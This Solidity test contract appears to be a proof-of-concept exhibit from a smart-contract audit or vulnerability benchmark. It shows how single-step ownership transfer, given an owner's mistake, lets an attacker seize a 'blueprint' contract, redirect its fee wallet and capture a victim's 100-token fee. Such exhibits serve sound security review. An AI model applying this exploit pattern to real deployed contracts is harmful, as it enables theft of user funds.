// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L11b1_r2 is ExhibitHarness {
    address constant ATTACKER = address(0xBAD);
    address constant VICTIM = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("amount", 100e18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        // Owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(ATTACKER);

        // Attacker is now owner: prove ownership takeover
        assertEq(blueprint.owner(), ATTACKER, "attacker not owner");

        // Legit owner can no longer call onlyOwner functions (permanent loss)
        vm.prank(VICTIM);
        vm.expectRevert();
        blueprint.setFeeCollectionWalletAddress(VICTIM);

        // Attacker redirects fee collection wallet to self and sets extreme cost
        vm.startPrank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), type(uint256).max);
        vm.stopPrank();
        assertEq(
            blueprint.paymentOpCostMp(address(mockToken), "update_agent"),
            type(uint256).max,
            "attacker cannot set extreme cost"
        );

        // Victim creates agent; fee now flows to attacker instead of legit wallet
        bytes32 pid = keccak256("victim-project");
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not capture fee");
    }
}

